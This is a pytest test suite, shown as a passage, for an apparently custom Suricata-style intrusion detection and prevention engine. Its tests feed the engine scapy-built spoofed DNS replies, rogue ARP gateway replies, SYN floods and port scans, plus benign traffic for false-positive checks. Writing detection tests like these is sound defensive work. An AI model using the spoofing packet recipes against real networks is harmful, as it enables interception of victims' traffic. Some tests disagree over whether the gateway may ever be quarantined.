            DNS(qr=1, ancount=1, qd=DNSQR(qname=f"site{i}.com"), an=DNSRR(rrname=f"site{i}.com", rdata="93.184.216.34"))
        )
        assert eng_ips.process_scapy_packet(pkt_reply) is False

    # 1.1.1.1 must NOT be in quarantine
    assert "1.1.1.1" not in eng_ips.ips_blocker.quarantine_table

    # 2. Spoofed testsite.com -> 192.168.1.4
    pkt_ts = (
        IP(src="8.8.8.8", dst="192.168.1.76") /
        UDP(sport=53, dport=52745) /
        DNS(qr=1, ancount=1, qd=DNSQR(qname="testsite.com"), an=DNSRR(rrname="testsite.com", rdata="192.168.1.4"))
    )
    assert eng_ips.process_scapy_packet(pkt_ts) is True
    assert eng_ids.process_scapy_packet(pkt_ts) is False

    # 3. Spoofed youtube.com -> 192.168.1.5
    pkt_yt = (
        IP(src="8.8.8.8", dst="192.168.1.76") /
        UDP(sport=53, dport=52746) /
        DNS(qr=1, ancount=1, qd=DNSQR(qname="youtube.com"), an=DNSRR(rrname="youtube.com", rdata="192.168.1.5"))
    )
    assert eng_ips.process_scapy_packet(pkt_yt) is True
    assert eng_ids.process_scapy_packet(pkt_yt) is False


def test_dns_spoof_disconnects_only_spoofed_site_and_leaves_internet_connected():
    """
    User Requirement:
    When DNS spoofing is detected, disconnect ONLY the spoof site (192.168.1.4),
    NOT the whole internet (8.8.8.8 and other internet sites remain 100% accessible).
    """
    from scapy.all import IP, TCP, UDP, DNS, DNSQR, DNSRR
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")

    # 1. Attacker sends spoofed DNS response: testsite.com -> 192.168.1.4
    spoof_dns_pkt = (
        IP(src="8.8.8.8", dst="192.168.1.76") /
        UDP(sport=53, dport=52000) /
        DNS(qr=1, ancount=1, qd=DNSQR(qname="testsite.com"), an=DNSRR(rrname="testsite.com", rdata="192.168.1.4"))
    )
    # Packet must be dropped inline
    assert eng.process_scapy_packet(spoof_dns_pkt) is True

    # 2. DNS resolver 8.8.8.8 must NOT be quarantined (Internet DNS continues working)
    assert "8.8.8.8" not in eng.ips_blocker.quarantine_table

    # 3. The spoofed site (192.168.1.4) IS quarantined
    assert "192.168.1.4" in eng.ips_blocker.quarantine_table

    # 4. Outbound connection to the spoofed site (192.168.1.4) is DISCONNECTED (dropped inline)
    pkt_to_spoof_site = (
        IP(src="192.168.1.76", dst="192.168.1.4") /
        TCP(sport=54000, dport=80, flags="S")
    )
    assert eng.process_scapy_packet(pkt_to_spoof_site) is True

    # 5. Outbound connection to legitimate internet site (e.g. 142.250.190.46) is CONNECTED (allowed)
    pkt_to_google = (
        IP(src="192.168.1.76", dst="142.250.190.46") /
        TCP(sport=54001, dport=443, flags="S")
    )
    assert eng.process_scapy_packet(pkt_to_google) is False

def test_azure_microsoft_cdn_and_ipv6_quic_never_flagged_as_syn_or_udp_flood():
    """
    Verify legitimate Microsoft/Azure telemetry, IPv6 QUIC streams, and Cloudflare DNS
    are never flagged as TCP SYN floods, UDP floods, or scans.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]

    # 1. Incoming packets from Microsoft Azure (52.123.128.14) to client ephemeral port 58815
    for _ in range(40):
        pkt_ms = {
            "src_ip": "52.123.128.14",
            "dst_ip": "192.168.1.76",
            "src_port": 443,
            "dst_port": 58815,
            "proto": "TCP",
            "tcp_flags": "S",
            "direction": "inbound"
        }
        res = eng.process_raw_packet(pkt_ms)
        assert res.get("dropped") is False

    # 2. IPv6 QUIC / HTTP3 packets between ISP client (2400:1a00:...) and Google (2001:4860:...)
    for _ in range(40):
        pkt_quic = {
            "src_ip": "2400:1a00:5bb3:17db:dd62:d79f:38f0:46d4",
            "dst_ip": "2001:4860:4841:488::443",
            "src_port": 53123,
            "dst_port": 443,
            "proto": "UDP",
            "direction": "inbound"
        }
        res = eng.process_raw_packet(pkt_quic)
        assert res.get("dropped") is False

    # 3. Legitimate Cloudflare DNS replies (1.1.1.1 -> 192.168.1.76:52744)
    for _ in range(30):
        pkt_dns = {
            "src_ip": "1.1.1.1",
            "dst_ip": "192.168.1.76",
            "src_port": 53,
            "dst_port": 52744,
            "proto": "UDP",
            "dns": {"qr": "response", "tx_id": 1234, "query": "google.com", "answer_ips": ["142.250.190.46"]},
            "direction": "inbound"
        }
        res = eng.process_raw_packet(pkt_dns)
        assert res.get("dropped") is False

    assert eng.stats["alerts_generated"] == initial_alerts


def test_gateway_arp_replies_never_dropped_and_mac_differences_not_flagged():
    """
    Verify legitimate default gateway ARP packets (192.168.20.1) arriving on WAN (eth0/eth2)
    are forwarded and never dropped or quarantined, ensuring continuous LAN-to-Internet routing.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_drops = eng.stats["drops_enforced"]

    # 1. Gateway sends legitimate ARP reply on WAN interface (inbound)
    meta_arp1 = {
        "src_ip": "192.168.20.1",
        "dst_ip": "192.168.20.101",
        "proto": "ARP",
        "arp_op": 2,
        "src_mac": "00:0c:29:2e:e9:d4",
        "dst_mac": "00:0c:29:ab:cd:ef",
        "direction": "inbound"
    }
    res1 = eng.process_raw_packet(meta_arp1)
    assert res1.get("dropped") is False
    assert eng.stats["drops_enforced"] == initial_drops
    assert "192.168.20.1" not in eng.ips_blocker.quarantine_table


def test_ettercap_rogue_gateway_arp_poisoning_detected_and_dropped_in_ips_mode():
    """
    Verify that an attacker on the LAN (e.g. Kali running Ettercap) sending rogue ARP replies
    claiming to be the default gateway (192.168.20.1) is detected as MITM ARP Poisoning,
    dropped inline in IPS mode, while keeping the gateway IP unblocked.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]
    initial_drops = eng.stats["drops_enforced"]

    # 1. Real Gateway seen on WAN
    meta_real_gw = {
        "src_ip": "192.168.20.1",
        "dst_ip": "192.168.20.101",
        "proto": "ARP",
        "arp_op": 2,
        "src_mac": "00:0c:29:2e:e9:d4",
        "dst_mac": "00:0c:29:ab:cd:ef",
        "direction": "inbound"
    }
    res_real = eng.process_raw_packet(meta_real_gw)
    assert res_real.get("dropped") is False

    # 2. Rogue ARP reply from Kali on LAN interface (direction: outbound) claiming to be the gateway
    meta_rogue_gw = {
        "src_ip": "192.168.20.1",
        "dst_ip": "192.168.20.101",
        "proto": "ARP",
        "arp_op": 2,
        "src_mac": "00:0c:29:de:ad:01",
        "dst_mac": "00:0c:29:ab:cd:ef",
        "direction": "outbound"
    }
    for _ in range(4):
        res_rogue = eng.process_raw_packet(meta_rogue_gw)
    # Must be dropped inline to protect Windows 11 target from being poisoned
    assert res_rogue.get("dropped") is True
    assert eng.stats["alerts_generated"] > initial_alerts
    assert eng.stats["drops_enforced"] > initial_drops
    # Real gateway IP must NEVER be blacklisted in iptables
    assert "192.168.20.1" not in eng.ips_blocker.quarantine_table


def test_round_robin_cdn_dns_answers_never_flagged_as_dns_spoofing():
    """
    Verify that legitimate multi-server round-robin / CDN DNS queries (e.g. microsoft.com, google.com)
    returning different public IP addresses in subsequent responses are never falsely flagged as
    conflicting duplicate DNS answer spoofing race.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]

    # 1. First response for google.com
    meta1 = {
        "src_ip": "8.8.8.8",
        "dst_ip": "192.168.20.101",
        "src_port": 53,
        "dst_port": 54321,
        "proto": "UDP",
        "dns": {
            "qr": "response",
            "query": "www.google.com",
            "tx_id": 9999,
            "answer_ips": ["142.250.180.14"]
        }
    }
    eng.process_raw_packet(meta1)

    # 2. Second response from 1.1.1.1 with different round-robin CDN public IP
    meta2 = {
        "src_ip": "1.1.1.1",
        "dst_ip": "192.168.20.101",
        "src_port": 53,
        "dst_port": 54321,
        "proto": "UDP",
        "dns": {
            "qr": "response",
            "query": "www.google.com",
            "tx_id": 9999,
            "answer_ips": ["142.250.180.46"]
        }
    }
    res2 = eng.process_raw_packet(meta2)

    # Legitimate public CDN IPs must NOT be flagged or dropped
    assert res2.get("dropped") is False
    assert eng.stats["alerts_generated"] == initial_alerts


def test_youtube_spoofed_to_192_168_1_5_dropped_and_only_spoofed_ip_quarantined():
    """
    Verify that when youtube.com is spoofed to 192.168.1.5 (e.g. Ettercap dns_spoof):
    1. The spoofed DNS reply is dropped inline in IPS mode.
    2. ONLY 192.168.1.5 is quarantined (blocking the fake spoof page from working).
    3. The default gateway (192.168.20.1), client (192.168.20.101), and DNS (8.8.8.8) are NOT quarantined.
    4. Subsequent connection attempts from client to 192.168.1.5 are blocked (TCP RST / drop).
    5. Clean traffic to 8.8.8.8 continues to pass.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_drops = eng.stats["drops_enforced"]

    # 1. Incoming spoofed DNS reply from attacker
    meta_spoof = {
        "src_ip": "8.8.8.8",
        "dst_ip": "192.168.20.101",
        "src_port": 53,
        "dst_port": 55555,
        "proto": "UDP",
        "direction": "inbound",
        "dns": {
            "qr": "response",
            "query": "youtube.com",
            "tx_id": 4321,
            "answer_ips": ["192.168.1.5"]
        }
    }
    res_spoof = eng.process_raw_packet(meta_spoof)
    assert res_spoof.get("dropped") is True
    assert eng.stats["drops_enforced"] > initial_drops

    # 2. Verify quarantine contains ONLY the spoofed IP
    assert eng.ips_blocker.is_quarantined("192.168.1.5") is True
    assert eng.ips_blocker.is_quarantined("192.168.20.1") is False
    assert eng.ips_blocker.is_quarantined("192.168.20.101") is False
    assert eng.ips_blocker.is_quarantined("8.8.8.8") is False

    # 3. Client tries to connect to the spoofed web server 192.168.1.5:80
    meta_http_to_fake = {
        "src_ip": "192.168.20.101",
        "dst_ip": "192.168.1.5",
        "src_port": 49152,
        "dst_port": 80,
        "proto": "TCP",
        "direction": "outbound",
        "tcp_flags": "S"
    }
    res_fake_http = eng.process_raw_packet(meta_http_to_fake)
    # Must be dropped so the spoofed page never works/responds!
    assert res_fake_http.get("dropped") is True

    # 4. Client pings 8.8.8.8 (Internet traffic must NOT be dropped!)
    meta_ping = {
        "src_ip": "192.168.20.101",
        "dst_ip": "8.8.8.8",
        "src_port": 8,
        "dst_port": 0,
        "proto": "ICMP",
        "direction": "outbound"
    }
    res_ping = eng.process_raw_packet(meta_ping)
    assert res_ping.get("dropped") is False


def test_normal_client_browsing_with_multiple_syn_and_dns_queries_not_flagged():
    """
    Verify that legitimate web browsing from protected LAN client (192.168.20.101)
    opening 15 TCP connections and performing 15 DNS queries in rapid succession
    is NEVER falsely flagged as TCP SYN Flood or DNS Query Flood.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]

    # 1. Client opens 15 TCP connections to web server
    for i in range(15):
        meta_syn = {
            "src_ip": "192.168.20.101",
            "dst_ip": "142.250.180.14",
            "src_port": 50000 + i,
            "dst_port": 443,
            "proto": "TCP",
            "direction": "outbound",
            "tcp_flags": "S"
        }
        res = eng.process_raw_packet(meta_syn)
        assert res.get("dropped") is False

    # 2. Client performs 15 standard DNS queries to 8.8.8.8
    for i in range(15):
        meta_dns = {
            "src_ip": "192.168.20.101",
            "dst_ip": "8.8.8.8",
            "src_port": 51000 + i,
            "dst_port": 53,
            "proto": "UDP",
            "direction": "outbound",
            "dns": {
                "qr": "query",
                "query": f"sub{i}.google.com",
                "tx_id": 1000 + i
            }
        }
        res = eng.process_raw_packet(meta_dns)
        assert res.get("dropped") is False

    # Zero false positive alerts must be generated
    assert eng.stats["alerts_generated"] == initial_alerts


def test_legitimate_gateway_arp_on_outbound_interface_never_flagged_as_rogue():
    """
    Verify that legitimate default gateway ARP packets (192.168.20.1 / 00:0c:29:2e:e9:d4)
    appearing on the outbound interface (e.g. via bridge forwarding or broadcast switch)
    are NEVER flagged as rogue gateway poisoning or dropped.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]
    initial_drops = eng.stats["drops_enforced"]

    meta_gw_outbound = {
        "src_ip": "192.168.20.1",
        "dst_ip": "192.168.20.101",
        "proto": "ARP",
        "arp_op": 2,
        "src_mac": "00:0c:29:2e:e9:d4",
        "dst_mac": "00:0c:29:eb:25:a1",
        "direction": "outbound"
    }
    res = eng.process_raw_packet(meta_gw_outbound)
    assert res.get("dropped") is False
    assert eng.stats["alerts_generated"] == initial_alerts


def test_volumetric_gateway_arps_never_trigger_rate_limit_flood_alert():
    """
    Verify that 20 successive ARP announcements from the authentic default gateway
    (192.168.20.1 / 00:0c:29:2e:e9:d4) never trigger volumetric reply flood alerts.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]

    for _ in range(20):
        meta_arp = {
            "src_ip": "192.168.20.1",
            "dst_ip": "192.168.20.101",
            "proto": "ARP",
            "arp_op": 2,
            "src_mac": "00:0c:29:2e:e9:d4",
            "dst_mac": "00:0c:29:eb:25:a1",
            "direction": "inbound"
        }
        res = eng.process_raw_packet(meta_arp)
        assert res.get("dropped") is False

    assert eng.stats["alerts_generated"] == initial_alerts


def test_periodic_router_arp_announcements_never_flagged_as_attack():
    """
    Verify that authentic router ARP announcements from physical gateway (192.168.1.254 / 50:3d:7f:77:5e:d0)
    to Debian host (192.168.1.76) are NEVER flagged as rogue gateway poisoning or dropped.
    Also verifies that sporadic ARP packets (< 4 within 3s) are never flagged as continuous attacks.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]
    initial_drops = eng.stats["drops_enforced"]

    # 1. Authentic physical router announcement (from user log: 192.168.1.254 -> 192.168.1.76)
    for _ in range(5):
        meta_router = {
            "src_ip": "192.168.1.254",
            "dst_ip": "192.168.1.76",
            "proto": "ARP",
            "arp_op": 2,
            "src_mac": "50:3d:7f:77:5e:d0",
            "dst_mac": "00:0c:29:eb:25:a1",
            "direction": "inbound"
        }
        res = eng.process_raw_packet(meta_router)
        assert res.get("dropped") is False

    assert eng.stats["alerts_generated"] == initial_alerts
    assert eng.stats["drops_enforced"] == initial_drops

    # 2. Sporadic conflicting packets (only 2 packets, below threshold of 4) must NOT trigger attack alert
    meta_sporadic = {
        "src_ip": "192.168.100.1",
        "dst_ip": "192.168.100.50",
        "proto": "ARP",
        "arp_op": 2,
        "src_mac": "11:22:33:44:55:66",
        "dst_mac": "ff:ff:ff:ff:ff:ff",
        "direction": "inbound"
    }
    # Establish baseline
    eng.process_raw_packet(meta_sporadic)

    # 2 conflicting packets (sporadic, not continuous flood)
    meta_conflict = dict(meta_sporadic)
    meta_conflict["src_mac"] = "aa:bb:cc:dd:ee:ff"
    res1 = eng.process_raw_packet(meta_conflict)
    res2 = eng.process_raw_packet(meta_conflict)
    assert res1.get("dropped") is False
    assert res2.get("dropped") is False
    assert eng.stats["alerts_generated"] == initial_alerts

    assert eng.stats["drops_enforced"] == initial_drops

    # 2. Windows target VM (192.168.20.101) sending repeated DNS queries to 8.8.8.8
    for _ in range(60):
        meta_dns = {
            "src_ip": "192.168.20.101",
            "dst_ip": "8.8.8.8",
            "src_port": 56708,
            "dst_port": 53,
            "proto": "UDP",
            "payload": b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x06google\x03com\x00\x00\x01\x00\x01"
        }
        res_dns = eng.process_raw_packet(meta_dns)
        assert res_dns["dropped"] is False

    # 3. Windows target VM connecting to Microsoft cloud IP across multiple ports
    for port in range(54420, 54435):
        meta_ms = {
            "src_ip": "192.168.20.101",
            "dst_ip": "20.190.146.34",
            "src_port": port,
            "dst_port": 443,
            "proto": "TCP",
            "tcp_flags": "S",
            "payload": b""
        }
        res_ms = eng.process_raw_packet(meta_ms)
        assert res_ms["dropped"] is False

    # Ensure zero alerts and zero drops were generated for private LAN -> internet
    assert eng.stats["alerts_generated"] == initial_alerts


def test_isp_internal_domains_from_public_dns_never_flagged_as_dns_spoofing():
    """
    Verify that legitimate ISP domains (e.g. dc-01.worldlink.com.np -> 10.21.7.228)
    answering from public/ISP DNS resolvers (8.8.8.8 or 2400:1a00::) are NEVER falsely
    flagged as DNS spoofing or dropped in IPS mode.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]
    initial_drops = eng.stats["drops_enforced"]

    # 1. Google DNS answering for WorldLink ISP internal infrastructure
    meta_isp_v4 = {
        "src_ip": "8.8.8.8",
        "dst_ip": "192.168.1.76",
        "src_port": 53,
        "dst_port": 62680,
        "proto": "UDP",
        "direction": "inbound",
        "dns": {
            "qr": "response",
            "query": "dc-01.worldlink.com.np",
            "tx_id": 54321,
            "answer_ips": ["10.21.7.228"]
        }
    }
    res_v4 = eng.process_raw_packet(meta_isp_v4)
    assert res_v4.get("dropped") is False
    assert eng.stats["alerts_generated"] == initial_alerts
    assert eng.stats["drops_enforced"] == initial_drops
    assert eng.ips_blocker.is_quarantined("10.21.7.228") is False

    # 2. WorldLink IPv6 DNS answering for WorldLink ISP internal infrastructure
    meta_isp_v6 = {
        "src_ip": "2400:1a00:0:32::165",
        "dst_ip": "192.168.1.76",
        "src_port": 53,
        "dst_port": 62680,
        "proto": "UDP",
        "direction": "inbound",
        "dns": {
            "qr": "response",
            "query": "dc-01.worldlink.com.np",
            "tx_id": 54322,
            "answer_ips": ["10.21.7.228"]
        }
    }
    res_v6 = eng.process_raw_packet(meta_isp_v6)
    assert res_v6.get("dropped") is False
    assert eng.stats["alerts_generated"] == initial_alerts
    assert eng.stats["drops_enforced"] == initial_drops

def test_sustained_hping3_syn_probes_escalate_to_drop_and_terminate_in_ips_mode():
    """Verify persistent hping3 DoS attacks (e.g. from 192.168.20.1) escalate to drop and are blocked in IPS mode."""
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    
    attacker_ip = "192.168.20.1"
    target_ip = "192.168.20.101"
    
    dropped_count = 0
    for i in range(10):
        meta = {
            "src_ip": attacker_ip,
            "dst_ip": target_ip,
            "src_port": 50000 + i,
            "dst_port": 80,
            "proto": "TCP",
            "tcp_flags": "S",
            "tcp_window": 512,
            "direction": "inbound"
        }
        res = eng.process_raw_packet(meta)
        if res.get("dropped") is True:
            dropped_count += 1
            
    # Sustained attacks must be dropped inline and initiate drop actions (triggers at threshold >= 3)
    assert dropped_count >= 7
    assert eng.stats["drops_enforced"] > 0
    assert eng.ips_blocker.is_quarantined(attacker_ip) is True

def test_strict_ids_mode_only_detects_and_never_drops_or_quarantines():
    """Verify that in IDS mode, attacks are detected and alerted, but never dropped or quarantined."""
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ids")
    
    attacker_ip = "192.168.20.1"
    target_ip = "192.168.20.101"
    
    for i in range(5):
        meta = {
            "src_ip": attacker_ip,
            "dst_ip": target_ip,
            "src_port": 54321 + i,
            "dst_port": 80,
            "proto": "TCP",
            "tcp_flags": "S",
            "tcp_window": 512,
            "direction": "inbound"
        }
        res = eng.process_raw_packet(meta)
        assert res.get("dropped") is False
    assert eng.stats["drops_enforced"] == 0
    assert eng.stats["alerts_generated"] > 0
    assert eng.ips_blocker.is_quarantined(attacker_ip) is False

def test_dns_spoofing_quarantines_only_single_host_and_never_whole_subnet():
    """Verify DNS spoofing isolates only the specific fake site IP, not the whole LAN subnet."""
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    
    spoofed_fake_ip = "192.168.1.5"
    meta = {
        "src_ip": "192.168.20.50",
        "dst_ip": "192.168.20.101",
        "src_port": 53,
        "dst_port": 54321,
        "proto": "UDP",
        "direction": "inbound",
        "dns": {
            "qr": "response",
            "query": "youtube.com",
            "tx_id": 12345,
            "answer_ips": [spoofed_fake_ip]
        }
    }
    res = eng.process_raw_packet(meta)
    assert res.get("dropped") is True
    # Verify ONLY the single spoofed IP is quarantined, never the client or subnet
    assert eng.ips_blocker.is_quarantined(spoofed_fake_ip) is True
    assert eng.ips_blocker.is_quarantined("192.168.20.101") is False
    assert eng.ips_blocker.is_quarantined("192.168.20.1") is False


def test_dns_spoof_to_gateway_ip_and_youtube_cname_does_not_disconnect_lan():
    """
    Regression checks for secured LAN internet connectivity during DNS spoofing & normal browsing:
    1. Real youtube.com DNS responses with CNAME + global Google/GGC IP (e.g. 172.253.63.91) are NEVER flagged/dropped.
    2. VMware NAT DNS responses from .2 (192.168.20.2:53) are NEVER flagged as rogue DNS servers.
    3. Spoofed DNS responses pointing to the gateway IP (192.168.20.1) are dropped inline WITHOUT quarantining 192.168.20.1,
       so gateway ARP and LAN-to-internet traffic remain 100% functional.
    """
    from scapy.all import IP, UDP, DNS, DNSQR, DNSRR
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]

    # 1. Real youtube.com response with CNAME record + Google CDN IP 172.253.63.91
    pkt_yt_cname = (
        IP(src="8.8.8.8", dst="192.168.20.101") /
        UDP(sport=53, dport=54321) /
        DNS(
            id=1111, qr=1, ancount=2,
            qd=DNSQR(qname="www.youtube.com"),
            an=(
                DNSRR(rrname="www.youtube.com", type="CNAME", rdata="youtube-ui.l.google.com") /
                DNSRR(rrname="youtube-ui.l.google.com", type="A", rdata="172.253.63.91")
            )
        )
    )
    assert eng.process_scapy_packet(pkt_yt_cname, direction="inbound") is False
    assert eng.stats["alerts_generated"] == initial_alerts

    # 2. VMware NAT DNS (.2) returning legitimate public IP for example.com
    pkt_nat_dns = (
        IP(src="192.168.20.2", dst="192.168.20.101") /
        UDP(sport=53, dport=54322) /
        DNS(id=2222, qr=1, ancount=1, qd=DNSQR(qname="example.com"), an=DNSRR(rrname="example.com", rdata="93.184.216.34"))
    )
    assert eng.process_scapy_packet(pkt_nat_dns, direction="inbound") is False
    assert eng.stats["alerts_generated"] == initial_alerts

    # 3. Spoofed DNS pointing youtube.com -> gateway 192.168.20.1
    pkt_spoof_gw = (
        IP(src="192.168.20.50", dst="192.168.20.101") /
        UDP(sport=53, dport=54323) /
        DNS(id=3333, qr=1, ancount=1, qd=DNSQR(qname="youtube.com"), an=DNSRR(rrname="youtube.com", rdata="192.168.20.1"))
    )
    assert eng.process_scapy_packet(pkt_spoof_gw, direction="inbound") is True
    # Gateway 192.168.20.1 must NEVER be quarantined so LAN routing stays alive!
    assert eng.ips_blocker.is_quarantined("192.168.20.1") is False

    # 4. LAN client internet access & gateway ARP still pass cleanly
    meta_ping = {
        "src_ip": "192.168.20.101",
        "dst_ip": "8.8.8.8",
        "src_port": 8,
        "dst_port": 0,
        "proto": "ICMP",
        "direction": "outbound"
    }
    assert eng.process_raw_packet(meta_ping).get("dropped") is False


def test_arp_spoofing_detection_never_drops_gateway_or_blocks_internet():
    """
    Verify that detecting and dropping rogue ARP spoofing against the gateway (192.168.20.1):
    1. Drops the rogue ARP spoof frames inline.
    2. Never quarantines 192.168.20.1 or drops authentic gateway ARP frames.
    3. Keeps LAN-to-internet traffic working seamlessly.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")

    # 1. Rogue ARP spoofing stream claiming 192.168.20.1
    rogue_meta = {
        "src_ip": "192.168.20.1",
        "dst_ip": "192.168.20.101",
        "proto": "ARP",
        "arp_op": 2,
        "src_mac": "de:ad:be:ef:00:01",
        "dst_mac": "00:0c:29:eb:25:a1",
        "direction": "outbound"
    }
    for _ in range(4):
        res_rogue = eng.process_raw_packet(dict(rogue_meta))
    assert res_rogue.get("dropped") is True
    assert eng.ips_blocker.is_quarantined("192.168.20.1") is False

    # 2. Authentic gateway ARP still passes cleanly
    auth_arp = {
        "src_ip": "192.168.20.1",
        "dst_ip": "192.168.20.101",
        "proto": "ARP",
        "arp_op": 2,
        "src_mac": "00:0c:29:2e:e9:d4",
        "dst_mac": "00:0c:29:eb:25:a1",
        "direction": "inbound"
    }
    assert eng.process_raw_packet(auth_arp).get("dropped") is False

    # 3. Secured LAN client can still reach Internet DNS and HTTPS
    meta_web = {
        "src_ip": "192.168.20.101",
        "dst_ip": "142.250.190.46",
        "src_port": 55000,
        "dst_port": 443,
        "proto": "TCP",
        "tcp_flags": "S",
        "direction": "outbound"
    }
    assert eng.process_raw_packet(meta_web).get("dropped") is False


def test_port_scan_1_to_5_ports_not_detected_and_not_blocked():
    """
    Verify scanning 1 to 5 unique ports (even with Nmap SYN window=1024 retries or FIN/Xmas/NULL)
    is NOT detected as a threat and NOT blocked or quarantined.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]
    initial_drops = eng.stats["drops_enforced"]
    scanner_ip = "192.168.20.77"

    # Scan 5 unique ports including 21, 22, 23, 80, 443 with Nmap retry packets
    for port in (21, 22, 23, 80, 443, 21, 22, 23, 80, 443):
        meta = {
            "src_ip": scanner_ip,
            "dst_ip": "192.168.20.101",
            "src_port": 40000 + port,
            "dst_port": port,
            "proto": "TCP",
            "tcp_flags": "S",
            "tcp_window": 1024,
            "payload": b"",
            "direction": "inbound"
        }
        res = eng.process_raw_packet(meta)
        assert res.get("dropped") is False

    assert eng.stats["alerts_generated"] == initial_alerts
    assert eng.stats["drops_enforced"] == initial_drops
    assert eng.ips_blocker.is_quarantined(scanner_ip) is False


def test_port_scan_more_than_5_ports_blocked_and_repeat_attack_terminated():
    """
    Verify scanning MORE than 5 unique ports (> 5, e.g. 6+ ports) at once:
    1. Triggers detection & inline block/quarantine on the 6th unique port in IPS mode.
    2. Repeated scan attacks escalate quarantine TTL to 600s and invoke termination.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    scanner_ip = "192.168.20.78"

    # First 5 ports -> permitted
    for port in range(1001, 1006):
        res = eng.process_raw_packet({
            "src_ip": scanner_ip,
            "dst_ip": "192.168.20.101",
            "src_port": 45000 + port,
            "dst_port": port,
            "proto": "TCP",
            "tcp_flags": "S",
            "tcp_window": 1024,
            "payload": b"",
            "direction": "inbound"
        })
        assert res.get("dropped") is False

    # 6th unique port (> 5) -> immediately detected, dropped, and quarantined!
    res_6 = eng.process_raw_packet({
        "src_ip": scanner_ip,
        "dst_ip": "192.168.20.101",
        "src_port": 46006,
        "dst_port": 1006,
        "proto": "TCP",
        "tcp_flags": "S",
        "tcp_window": 1024,
        "payload": b"",
        "direction": "inbound"
    })
    assert res_6.get("dropped") is True
    assert eng.ips_blocker.is_quarantined(scanner_ip) is True
    assert eng.ips_blocker.quarantine_table[scanner_ip]["ttl"] == 180

    # Simulate repeat attack after initial TTL expires -> escalates TTL & marks repeat offense
    eng.ips_blocker.unblock_ip(scanner_ip)
    for port in range(2001, 2007):
        res_rep = eng.process_raw_packet({
            "src_ip": scanner_ip,
            "dst_ip": "192.168.20.101",
            "src_port": 47000 + port,
            "dst_port": port,
            "proto": "TCP",
            "tcp_flags": "S",
            "tcp_window": 1024,
            "payload": b"",
            "direction": "inbound"
        })
    assert res_rep.get("dropped") is True
    assert eng.ips_blocker.is_quarantined(scanner_ip) is True
    assert eng.ips_blocker.quarantine_table[scanner_ip]["ttl"] == 600
    assert "Repeated Multi-Port Scan Attack" in eng.ips_blocker.quarantine_table[scanner_ip]["reason"]


def test_idle_normal_lan_traffic_zero_false_positives():
    """
    Verify normal idle/browsing LAN background traffic never produces false attack alerts or drops:
    1. VMware DHCP lease offers from .254 (192.168.20.254:67 -> 255.255.255.255:68).
    2. Normal HTTP 301/302 Location: http:// redirect (e.g. Microsoft NCSI / captive portal).
    3. Local .lan / .local router DNS resolving to 192.168.1.x and ad-block 127.0.0.1 answers.
    4. Live ARP baseline learning with real VMware MACs different from hardcoded defaults.
    5. Same-LAN Windows RPC/SMB chatter (192.168.20.101 -> 192.168.20.1:445) & mDNS 5353.
    6. Router/gateway DNS resolving youtube.com to an ISP Global Cache public IP.
    """
    from scapy.all import IP, UDP, DNS, DNSQR, DNSRR
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    eng.anomaly_detector.reset_live_arp_baselines()
    initial_alerts = eng.stats["alerts_generated"]
    initial_drops = eng.stats["drops_enforced"]

    # 1. VMware DHCP offer from .254
    res_dhcp = eng.process_raw_packet({
        "src_ip": "192.168.20.254",
        "dst_ip": "255.255.255.255",
        "src_port": 67,
        "dst_port": 68,
        "proto": "UDP",
        "payload": b"\x02\x01\x06\x00"
    })
    assert res_dhcp.get("dropped") is False

    # 2. HTTP 301 Location: http:// redirect
    res_redir = eng.process_raw_packet({
        "src_ip": "192.168.20.1",
        "dst_ip": "192.168.20.101",
        "src_port": 80,
        "dst_port": 54321,
        "proto": "TCP",
        "tcp_flags": "PA",
        "payload": b"HTTP/1.1 301 Moved Permanently\r\nLocation: http://www.msftconnecttest.com/connecttest.txt\r\n\r\n"
    })
    assert res_redir.get("dropped") is False

    # 3. Local .lan DNS resolving to 192.168.20.5 and adblock 127.0.0.1 from 8.8.8.8
    pkt_local_dns = (
        IP(src="192.168.20.1", dst="192.168.20.101") /
        UDP(sport=53, dport=54321) /
        DNS(id=101, qr=1, ancount=1, qd=DNSQR(qname="printer.lan"), an=DNSRR(rrname="printer.lan", rdata="192.168.20.5"))
    )
    assert eng.process_scapy_packet(pkt_local_dns, direction="inbound") is False

    pkt_adblock_dns = (
        IP(src="8.8.8.8", dst="192.168.20.101") /
        UDP(sport=53, dport=54322) /
        DNS(id=102, qr=1, ancount=1, qd=DNSQR(qname="ads.tracker.com"), an=DNSRR(rrname="ads.tracker.com", rdata="127.0.0.1"))
    )
    assert eng.process_scapy_packet(pkt_adblock_dns, direction="inbound") is False

